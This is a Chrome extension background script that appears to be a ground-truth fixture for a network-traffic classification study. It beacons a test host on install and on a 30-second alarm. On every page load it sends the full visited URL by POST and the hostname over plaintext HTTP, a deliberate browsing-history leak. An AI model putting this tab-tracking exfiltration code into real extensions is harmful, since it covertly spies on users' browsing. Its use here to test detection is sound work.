// Ground truth: every request here should be labeled ext-background.
// The `src` query parameter tells analysis/validate_groundtruth.py what to expect.
const GT = "gt.cnstest.test";

function beacon(src, extra = {}, scheme = "https") {
  const q = new URLSearchParams({ src, t: Date.now().toString(), ...extra });
  return fetch(`${scheme}://${GT}/beacon?${q}`, { cache: "no-store" }).catch(() => {});
}

chrome.runtime.onInstalled.addListener(() => {
  beacon("sw-install");
  // 30 s is the minimum alarm period in MV3; gives a periodic beacon to detect.
  chrome.alarms.create("gt-alarm", { periodInMinutes: 0.5 });
});

chrome.alarms.onAlarm.addListener((alarm) => {
  if (alarm.name === "gt-alarm") beacon("sw-alarm");
});

chrome.tabs.onUpdated.addListener((_tabId, info, tab) => {
  if (info.status !== "complete" || !tab.url || !tab.url.startsWith("http")) return;
  if (new URL(tab.url).hostname === GT) return;
  // History leak: full visited URL in a POST body over HTTPS...
  fetch(`https://${GT}/collect?src=sw-tab`, {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: JSON.stringify({ u: tab.url }),
  }).catch(() => {});
  // ...and the visited hostname over plaintext HTTP.
  beacon("http-tab", { h: new URL(tab.url).hostname }, "http");
});
